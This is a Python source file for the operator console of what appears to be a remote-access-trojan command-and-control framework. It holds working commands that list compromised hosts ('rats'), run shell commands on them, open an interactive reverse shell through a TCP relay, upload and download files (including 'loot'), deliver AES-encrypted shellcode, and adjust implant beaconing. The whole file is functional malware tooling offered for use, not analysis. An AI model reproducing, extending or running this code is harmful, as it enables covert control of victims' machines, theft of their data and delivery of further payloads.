"""RatsMixin — rat management, shell, task, and module commands."""

import base64
import shlex
import time
from pathlib import Path

from .ui import (
    ok, err, info, warn,
    bold, cyan, grey, green,
    RESET, BOLD, GREEN,
    pad, table, print_output,
    fmt_ts, time_ago, rat_status, task_status,
)
from .api import rat_url, check, load_config, CONFIG_PATH


class RatsMixin:

    # ── Private helpers ───────────────────────────────────────────────────────

    def _find_shell_module(self, s, url):
        """Return the first os_shell module id, or None."""
        resp = check(s.get(f"{url}/api/search/modules",
                           params={"task_type": "os_shell", "title": "Shell Command"}))
        if not resp: return None
        mods = resp.json()
        if not mods:
            resp = check(s.get(f"{url}/api/search/modules",
                               params={"task_type": "os_shell"}))
            if not resp: return None
            mods = resp.json()
        if not mods:
            err("No os_shell module found. Try: reload")
            return None
        return mods[0]["id"]

    def _find_module_by_type(self, s, url, task_type, title=None):
        """Look up a module ID from the API by task_type and optional title."""
        params = {"task_type": task_type}
        if title:
            params["title"] = title
        resp = check(s.get(f"{url}/api/search/modules", params=params))
        if not resp: return None
        mods = resp.json()
        if not mods:
            err(f"No '{task_type}' module found — run 'reload' if recently added")
            return None
        return mods[0]["id"]

    def _resolve_module(self, ref):
        """Return a module dict from cache by # index or module ID."""
        ref = ref.strip()
        if ref.isdigit():
            idx = int(ref)
            if not self.module_cache:
                err("Module cache empty — run 'modules' first")
                return None
            if idx >= len(self.module_cache):
                err(f"Index {idx} out of range — run 'modules' to refresh")
                return None
            return self.module_cache[idx]
        m = next((m for m in self.module_cache if m["id"] == ref), None)
        if not m:
            err(f"Module '{ref}' not found — run 'modules' to refresh")
        return m

    def _dispatch_task(self, s, url, module_id, parameters, wait=True, timeout=60, rat_id=None):
        """Dispatch any module task to a rat (defaults to active rat).
        Returns (task_id, output) — output is None if not waiting or timed out."""
        target = rat_id or self.active_rat
        body   = {"module_id": module_id, "parameters": parameters}
        resp   = check(s.post(rat_url(url, target, "add_task"),
                              json=body,
                              headers={"Content-Type": "application/json"}))
        if not resp: return None, None
        task_id = resp.json().get("id", "?")
        if not wait:
            return task_id, None
        start = time.time()
        while time.time() - start < timeout:
            time.sleep(2)
            r2 = check(s.get(rat_url(url, target, "tasks")))
            if not r2: return task_id, None
            t = next((x for x in r2.json() if x["id"] == task_id), None)
            if t and t.get("completed_at", 0):
                return task_id, t.get("output", "")
        return task_id, None

    def _dispatch_and_wait(self, s, url, module_id, command, timeout=60):
        """Dispatch a shell command and block until output arrives."""
        _, output = self._dispatch_task(s, url, module_id, {"command": command}, timeout=timeout)
        return output

    def _shell_prompt(self):
        """Decode rat_id to produce a realistic shell prompt."""
        try:
            decoded = base64.b64decode(self.active_rat).decode(errors="replace")
            parts   = decoded.split(":")
            # format: rand5:imp_id:username:hostname:domain
            user = parts[2] if len(parts) > 2 else "user"
            host = parts[3] if len(parts) > 3 else "host"
            return f"{green(user)}@{cyan(host)} {BOLD}${RESET} "
        except Exception:
            return f"{cyan('shell')} {BOLD}${RESET} "

    # ── rats ──────────────────────────────────────────────────────────────────

    def do_rats(self, arg):
        """rats  —  List all rats"""
        from email.utils import parsedate_to_datetime
        s, url = self._session()
        if not s: return
        resp = check(s.get(f"{url}/api/rats"))
        if not resp: return
        # Use server clock from response Date header to avoid skew in multi-operator sessions
        try:
            ref_ms = parsedate_to_datetime(resp.headers['Date']).timestamp() * 1000
        except Exception:
            ref_ms = None
        rats = resp.json()
        self.rat_cache = [r["id"] for r in rats]
        if not rats:
            info("No rats registered yet.")
            return
        rows = []
        for i, r in enumerate(rats):
            rid      = r["id"]
            short_id = cyan(rid[:24]) + grey("…") if len(rid) > 24 else cyan(rid)
            rows.append([
                grey(str(i)),
                short_id,
                r.get("user",   grey("?")),
                r.get("host",   grey("?")),
                r.get("domain", grey("?")),
                time_ago(r.get("last_seen"), ref_ms),
                rat_status(r.get("last_seen"), ref_ms),
            ])
        table(rows, ["#", "RAT ID", "User", "Host", "Domain", "Last Seen", "Status"],
              title=f"Rats  {grey(f'({len(rats)} total)')}",
              max_col=28)

    # ── use ───────────────────────────────────────────────────────────────────

    def do_use(self, arg):
        """use <#|rat_id>  —  Set active rat context (use index from 'rats' or full id)"""
        rat_id = arg.strip()
        if not rat_id:
            err("Usage: use <#|rat_id>")
            return
        if rat_id.isdigit():
            idx = int(rat_id)
            if idx >= len(self.rat_cache):
                err(f"Index {idx} out of range — run 'rats' to refresh")
                return
            rat_id = self.rat_cache[idx]
        self.active_rat = rat_id
        self._update_prompt()
        ok(f"Active rat set  →  {cyan(rat_id)}")

    def complete_use(self, text, line, begidx, endidx):
        return [r for r in self.rat_cache if r.startswith(text)]

    # ── kill ──────────────────────────────────────────────────────────────────

    def do_kill(self, arg):
        """kill [# | rat_id | all]  —  Send die to implant then delete rat record"""
        s, url = self._session()
        if not s: return

        if arg.strip().lower() == "all":
            resp = check(s.get(f"{url}/api/rats"))
            if not resp: return
            rats = resp.json()
            if not rats:
                info("No rats to kill.")
                return
            module_id = self._find_module_by_type(s, url, "implant_control", title="Die")
            if not module_id:
                warn("Die module not found — deleting rat records only")
            for r in rats:
                rid = r["id"]
                if module_id:
                    self._dispatch_task(s, url, module_id, {}, wait=False, rat_id=rid)
                check(s.delete(rat_url(url, rid)))
            self.active_rat = None
            self._update_prompt()
            self.rat_cache = []
            ok(f"Killed {len(rats)} rat{'s' if len(rats) != 1 else ''}")
            return

        rat_id = arg.strip()
        if rat_id.isdigit():
            idx = int(rat_id)
            if not self.rat_cache:
                err("Rat cache empty — run 'rats' first")
                return
            if idx >= len(self.rat_cache):
                err(f"Index {idx} out of range — run 'rats' to refresh")
                return
            rat_id = self.rat_cache[idx]
        elif not rat_id:
            if not self._need_rat(): return
            rat_id = self.active_rat

        module_id = self._find_module_by_type(s, url, "implant_control", title="Die")
        if module_id:
            task_id, _ = self._dispatch_task(s, url, module_id, {}, wait=False, rat_id=rat_id)
            if task_id:
                info(f"Die queued  ({grey(task_id)})  — waiting for implant to pick it up …")
                deadline = time.time() + 60
                while time.time() < deadline:
                    time.sleep(2)
                    r2 = check(s.get(rat_url(url, rat_id, "tasks")))
                    if not r2: break
                    t = next((x for x in r2.json() if x["id"] == task_id), None)
                    if t and t.get("retrieved_at", 0):
                        info("Die task retrieved by implant")
                        break
                else:
                    warn("Timed out waiting for implant — deleting rat record anyway")
        else:
            warn("Die module not found — deleting rat record only")

        resp = check(s.delete(rat_url(url, rat_id)))
        if not resp: return
        ok(f"Killed  {cyan(rat_id[:24])}")
        if self.active_rat == rat_id:
            self.active_rat = None
            self._update_prompt()
        if rat_id in self.rat_cache:
            self.rat_cache.remove(rat_id)

    # ── back ──────────────────────────────────────────────────────────────────

    def do_back(self, arg):
        """back  —  Clear active rat context"""
        if self.active_rat:
            ok(f"Cleared  {cyan(self.active_rat)}")
        self.active_rat = None
        self._update_prompt()

    # ── info ──────────────────────────────────────────────────────────────────

    def do_info(self, arg):
        """info  —  Show active rat details"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return

        resp = check(s.get(rat_url(url, self.active_rat, "info")))
        if not resp: return
        r = resp.json()

        print(f"\n  {bold('RAT')}  {cyan(self.active_rat)}")
        print(f"  {'─' * 55}")
        for k, v in [
            ("User",       r.get("user",      grey("?"))),
            ("Host",       r.get("host",      grey("?"))),
            ("Domain",     r.get("domain",    grey("?"))),
            ("Task type",  r.get("task_type", grey("?"))),
            ("First seen", fmt_ts(r.get("first_seen"))),
            ("Last seen",  fmt_ts(r.get("last_seen"))),
            ("Status",     rat_status(r.get("last_seen"))),
        ]:
            print(f"  {grey(k+':'):<24} {v}")
        print()

    # ── shell (TCP reverse shell via station relay) ───────────────────────────

    def do_shell(self, arg):
        """shell [relay_host:port]  —  Reverse shell via station TCP relay"""
        import json, os, select, socket, sys, termios, tty

        if not self._need_rat(): return
        s, url = self._session()
        if not s: return

        # Resolve relay address: arg > saved config > prompt
        relay_addr = arg.strip() or None
        if not relay_addr:
            cfg = load_config() or {}
            relay_addr = cfg.get('relay')
        if not relay_addr:
            try:
                relay_addr = input(f"\n  {grey('station relay  host:port')} » ").strip()
                print()
            except (EOFError, KeyboardInterrupt):
                print()
                return
            if not relay_addr:
                return

        # Persist relay address for next time
        cfg = load_config() or {}
        if cfg.get('relay') != relay_addr:
            cfg['relay'] = relay_addr
            CONFIG_PATH.write_text(json.dumps(cfg, indent=2))

        try:
            relay_host, relay_port_s = relay_addr.rsplit(':', 1)
            relay_port = int(relay_port_s)
        except ValueError:
            err(f"Invalid relay address '{relay_addr}'  —  expected host:port")
            return

        # Find revshell module
        module_id = self._find_module_by_type(s, url, 'revshell')
        if not module_id: return

        # Generate 4-byte session token (8 hex chars) to pair operator + implant
        token_bytes = os.urandom(4)
        token_hex   = token_bytes.hex()

        # Connect to relay FIRST — thorn holds the "operator" slot
        info(f"Connecting to relay  {cyan(relay_addr)}  …")
        try:
            relay_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            relay_sock.settimeout(10)
            relay_sock.connect((relay_host, relay_port))
            relay_sock.sendall(token_bytes)
            relay_sock.settimeout(None)
        except Exception as e:
            err(f"Relay connect failed: {e}")
            return

        # Dispatch REVSHELL task — implant will connect as the "implant" slot
        task_id, _ = self._dispatch_task(s, url, module_id, {
            'host':  relay_host,
            'port':  str(relay_port),
            'token': token_hex,
        }, wait=False)
        if not task_id:
            relay_sock.close()
            return

        ok(f"Shell task dispatched  {grey(task_id)}")
        info(f"Waiting for implant to connect …  {grey('Ctrl+C to abort')}\n")

        # ── Phase 1: wait for implant in cooked mode (Ctrl+C still works) ────────
        initial = b''
        try:
            while not initial:
                r, _, _ = select.select([relay_sock], [], [], 1.0)
                if relay_sock in r:
                    initial = relay_sock.recv(4096)
                    if not initial:
                        err("Relay closed before implant connected")
                        relay_sock.close()
                        return
        except KeyboardInterrupt:
            print()
            relay_sock.close()
            return

        # ── Phase 2: implant connected — switch to raw interactive mode ────────
        old_settings = termios.tcgetattr(sys.stdin.fileno())
        try:
            tty.setraw(sys.stdin.fileno())
            sys.stdout.buffer.write(initial)
            sys.stdout.buffer.flush()
            relay_sock.setblocking(False)
            while True:
                try:
                    r, _, _ = select.select([relay_sock, sys.stdin], [], [], 1.0)
                except (ValueError, KeyboardInterrupt):
                    break
                if relay_sock in r:
                    try:
                        data = relay_sock.recv(4096)
                        if not data:
                            break
                        sys.stdout.buffer.write(data)
                        sys.stdout.buffer.flush()
                    except (BlockingIOError, OSError):
                        break
                if sys.stdin in r:
                    try:
                        ch = sys.stdin.buffer.read(1)
                        if ch:
                            # Local echo — cmd.exe has no console so won't echo back
                            if ch in (b'\r', b'\n'):
                                sys.stdout.buffer.write(b'\r\n')
                                sys.stdout.buffer.flush()
                                relay_sock.sendall(b'\r\n')
                            else:
                                if ch in (b'\x7f', b'\x08'):
                                    sys.stdout.buffer.write(b'\x08 \x08')
                                elif ch[0] >= 0x20:
                                    sys.stdout.buffer.write(ch)
                                sys.stdout.buffer.flush()
                                relay_sock.sendall(ch)
                    except OSError:
                        break
        except Exception:
            pass
        finally:
            try:
                termios.tcsetattr(sys.stdin.fileno(), termios.TCSADRAIN, old_settings)
            except Exception:
                pass
            relay_sock.close()

        print(f"\r\n  {grey('shell closed')}\r\n")

    # ── command ────────────────────────────────────────────────────────────────

    def do_command(self, arg):
        """command "<cmd>" [-w] [-t <secs>]  —  Run a single shell command on active rat"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return

        wait      = False
        timeout   = 60
        parts     = arg.split()
        cmd_parts = []
        i = 0
        while i < len(parts):
            if parts[i] in ("-w", "--wait"):
                wait = True
            elif parts[i] in ("-t", "--timeout") and i + 1 < len(parts):
                try:
                    timeout = int(parts[i + 1])
                    i += 1
                except ValueError:
                    pass
            else:
                cmd_parts.append(parts[i])
            i += 1

        command = " ".join(cmd_parts).strip('"\'')
        if not command:
            err("Usage: command \"<command>\"  [-w to wait for output]")
            return

        module_id = self._find_shell_module(s, url)
        if not module_id: return

        body = {"module_id": module_id, "parameters": {"command": command}}
        resp = check(s.post(rat_url(url, self.active_rat, "add_task"),
                            json=body,
                            headers={"Content-Type": "application/json"}))
        if not resp: return
        task_id = resp.json().get("id", "?")
        ok(f"Task scheduled  {cyan(task_id)}")
        info(f"Command: {command}")

        if not wait:
            info(f"Run  {grey(f'output {task_id}')}  when complete")
            return

        info("Waiting for output…")
        start = time.time()
        while time.time() - start < timeout:
            time.sleep(3)
            r2 = check(s.get(rat_url(url, self.active_rat, "tasks")))
            if not r2: return
            t = next((x for x in r2.json() if x["id"] == task_id), None)
            if t and t.get("completed_at", 0):
                ok(f"Completed in {int(time.time() - start)}s")
                print_output(t.get("output", ""))
                return

        warn(f"Timed out after {timeout}s — run:  output {task_id}")

    # ── tasks ─────────────────────────────────────────────────────────────────

    def do_tasks(self, arg):
        """tasks  —  Task history for active rat"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return
        resp = check(s.get(rat_url(url, self.active_rat, "tasks")))
        if not resp: return
        tasks = sorted(resp.json(),
                       key=lambda t: t.get("scheduled_at", 0), reverse=True)
        if not tasks:
            info("No tasks yet.")
            return
        rows = []
        for t in tasks:
            display = t.get("display") or t.get("module_id") or grey("?")
            preview = ""
            if t.get("output"):
                raw     = str(t["output"]).strip().replace("\n", " ")
                preview = raw[:50] + ("…" if len(raw) > 50 else "")
            rows.append([cyan(t["id"]), display, fmt_ts(t.get("scheduled_at")),
                         task_status(t), preview])
        table(rows, ["Task ID", "Description", "Scheduled", "Status", "Output Preview"],
              title=f"Tasks  {grey(f'({len(tasks)} total)')}")

    # ── output ────────────────────────────────────────────────────────────────

    def do_output(self, arg):
        """output <task_id>  —  Show full output of a task"""
        task_id = arg.strip()
        if not task_id:
            err("Usage: output <task_id>")
            return
        s, url = self._session()
        if not s: return

        if self.active_rat:
            resp = check(s.get(rat_url(url, self.active_rat, "tasks")))
            if not resp: return
            tasks = resp.json()
        else:
            resp = check(s.get(f"{url}/api/rats"))
            if not resp: return
            tasks = []
            for r in resp.json():
                r2 = check(s.get(rat_url(url, r["id"], "tasks")))
                if r2:
                    tasks.extend(r2.json())

        t = next((x for x in tasks if x["id"] == task_id), None)
        if not t:
            err(f"Task '{task_id}' not found")
            return

        display = t.get("display") or t.get("module_id") or "?"
        print(f"\n  {bold('Task')}  {cyan(t['id'])}")
        print(f"  {'─' * 55}")
        for k, v in [
            ("Description", display),
            ("Status",      task_status(t)),
            ("Scheduled",   fmt_ts(t.get("scheduled_at"))),
            ("Retrieved",   fmt_ts(t.get("retrieved_at"))),
            ("Completed",   fmt_ts(t.get("completed_at"))),
        ]:
            print(f"  {grey(k+':'):<24} {v}")
        print_output(t.get("output"))

    # ── modules ───────────────────────────────────────────────────────────────

    def do_modules(self, arg):
        """modules [search]  —  List available modules"""
        s, url = self._session()
        if not s: return
        params = {}
        parts  = arg.strip().split(None, 1)
        if parts:
            params["title"] = parts[0]
        resp = check(s.get(f"{url}/api/search/modules", params=params))
        if not resp: return
        mods = resp.json()
        if not mods:
            info("No modules found.")
            return
        self.module_cache = mods
        rows = [[grey(str(i)), cyan(m["id"]), m.get("task_type", grey("?")),
                 m.get("title", grey("?")), (m.get("description") or "")[:50]]
                for i, m in enumerate(mods)]
        table(rows, ["#", "ID", "Type", "Title", "Description"],
              title=f"Modules  {grey(f'({len(mods)} loaded)')}")

    # ── run ───────────────────────────────────────────────────────────────────

    def do_run(self, arg):
        """run <#|module_id> [key=value ...]  —  Dispatch any module to active rat"""
        if not self._need_rat(): return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            err(f"Parse error: {e}")
            return
        if not parts:
            err("Usage: run <#|module_id> [key=value ...]")
            return
        m = self._resolve_module(parts[0])
        if not m: return
        s, url = self._session()
        if not s: return
        params = {}
        for p in parts[1:]:
            if '=' in p:
                k, v = p.split('=', 1)
                params[k.strip()] = v.strip()
            else:
                err(f"Invalid parameter '{p}' — expected key=value")
                return
        info(f"Dispatching  {cyan(m.get('title', m['id']))}  …")
        task_id, output = self._dispatch_task(s, url, m["id"], params)
        if task_id is None: return
        if output is not None:
            ok("Completed")
            print_output(output)
        else:
            warn(f"No response — run:  output {task_id}")

    # ── sleep ─────────────────────────────────────────────────────────────────

    def do_sleep(self, arg):
        """sleep <ms>  —  Update beacon sleep interval on active rat"""
        if not self._need_rat(): return
        interval = arg.strip()
        if not interval or not interval.isdigit():
            err("Usage: sleep <milliseconds>  (e.g. sleep 30000)")
            return
        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "implant_control", title="Sleep Config")
        if not module_id: return
        info(f"Setting sleep interval to {cyan(interval)}ms …")
        task_id, output = self._dispatch_task(s, url, module_id, {"interval": interval})
        if task_id is None: return
        if output is not None:
            ok(output)
        else:
            info(f"Task queued  ({grey(task_id)})  — rat will apply on next beacon")
            info(f"Check result:  output {task_id}")

    # ── die ───────────────────────────────────────────────────────────────────

    def do_die(self, arg):
        """die  —  Instruct active rat to exit cleanly"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "implant_control", title="Die")
        if not module_id: return
        warn(f"Sending die to  {cyan(self.active_rat[:20])}  — implant will not respond")
        task_id, _ = self._dispatch_task(s, url, module_id, {}, wait=False)
        if task_id:
            ok(f"Die task queued  ({grey(task_id)})")

    # ── sysinfo ───────────────────────────────────────────────────────────────

    def do_sysinfo(self, arg):
        """sysinfo  —  Dump process/user/OS info from active rat (PEB/env/NT native)"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return
        module_id = self._find_shell_module(s, url)
        if not module_id: return
        info("Querying sysinfo …")
        output = self._dispatch_and_wait(s, url, module_id, "!info", timeout=30)
        if output is not None:
            print_output(output)
        else:
            warn("Timed out waiting for sysinfo response")

    # ── upload ────────────────────────────────────────────────────────────────

    def do_download(self, arg):
        """download <remote_path> <local_path>  —  Pull a file from the rat to the C2"""
        if not self._need_rat(): return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            err(f"Parse error: {e}")
            return
        if len(parts) != 2:
            err('Usage: download <remote_path> <local_path>')
            err('       download "C:\\Users\\Public\\loot.txt" /tmp/loot.txt')
            return
        remote_path, local_path = parts
        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "download", title="Download")
        if not module_id: return
        info(f"Downloading  {cyan(remote_path)}  →  {cyan(local_path)}  …")
        task_id, output = self._dispatch_task(
            s, url, module_id,
            {"remote_path": remote_path, "local_path": local_path},
            timeout=120)
        if task_id is None: return
        if output is not None:
            ok(output)
        else:
            warn(f"No response — run:  output {task_id}")

    # ── shellcode (inline encrypted delivery) ─────────────────────────────────

    def do_shellcode(self, arg):
        """shellcode <local_path>  —  AES-encrypt and deliver shellcode inline to rat"""
        if not self._need_rat(): return
        local_path = arg.strip()
        if not local_path:
            err("Usage: shellcode <local_path>")
            return
        path = Path(local_path).expanduser()
        if not path.exists():
            err(f"File not found: {path}")
            return

        # Encrypt using build config key/IV
        import sys as _sys
        _builder_dir = Path(__file__).parent.parent / "builder"
        if str(_builder_dir) not in _sys.path:
            _sys.path.insert(0, str(_builder_dir))
        try:
            from bab.config import load_config as load_build_cfg
            from bab.build  import patch_donut_bytes
            from Crypto.Cipher import AES
            from Crypto.Util.Padding import pad as pkcs7_pad
        except ImportError as e:
            err(f"Missing dependency: {e}  —  run: pip install pycryptodome")
            return

        build_cfg = load_build_cfg()
        key = build_cfg["key"].encode().ljust(32, b'\x00')[:32]
        iv  = build_cfg["iv"].encode().ljust(16, b'\x00')[:16]
        raw = patch_donut_bytes(path.read_bytes())
        enc = AES.new(key, AES.MODE_CBC, iv).encrypt(pkcs7_pad(raw, AES.block_size))
        payload = base64.b64encode(enc).decode()

        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "shellcode_load_inline")
        if not module_id: return

        info(f"Shellcode: {len(raw):,} bytes  →  {len(enc):,} bytes AES-256-CBC encrypted")
        task_id, _ = self._dispatch_task(s, url, module_id, {"payload": payload}, wait=False)
        if task_id is None: return
        ok(f"Shellcode dispatched  {grey(task_id)}")
        info(f"Check result:  output {task_id}")

    def complete_shellcode(self, text, line, begidx, endidx):
        return self._path_complete(text, line, begidx)

    # ── upload ────────────────────────────────────────────────────────────────

    def do_upload(self, arg):
        """upload <local_path> <remote_path>  —  Push a file from C2 to active rat"""
        if not self._need_rat(): return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            err(f"Parse error: {e}")
            return
        if len(parts) != 2:
            err('Usage: upload <local_path> <remote_path>')
            err('       upload /tmp/beacon.exe "C:\\Users\\Public\\beacon.exe"')
            return
        local_path, remote_path = parts
        if not Path(local_path).exists():
            err(f"Local file not found: {local_path}")
            return
        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "upload", title="Upload")
        if not module_id: return
        size = Path(local_path).stat().st_size
        info(f"Uploading  {cyan(local_path)}  ({size:,} bytes)  →  {cyan(remote_path)}  …")
        task_id, output = self._dispatch_task(
            s, url, module_id,
            {"local_path": local_path, "remote_path": remote_path},
            timeout=120)
        if task_id is None: return
        if output is not None:
            ok(output)
        else:
            warn(f"No response — run:  output {task_id}")
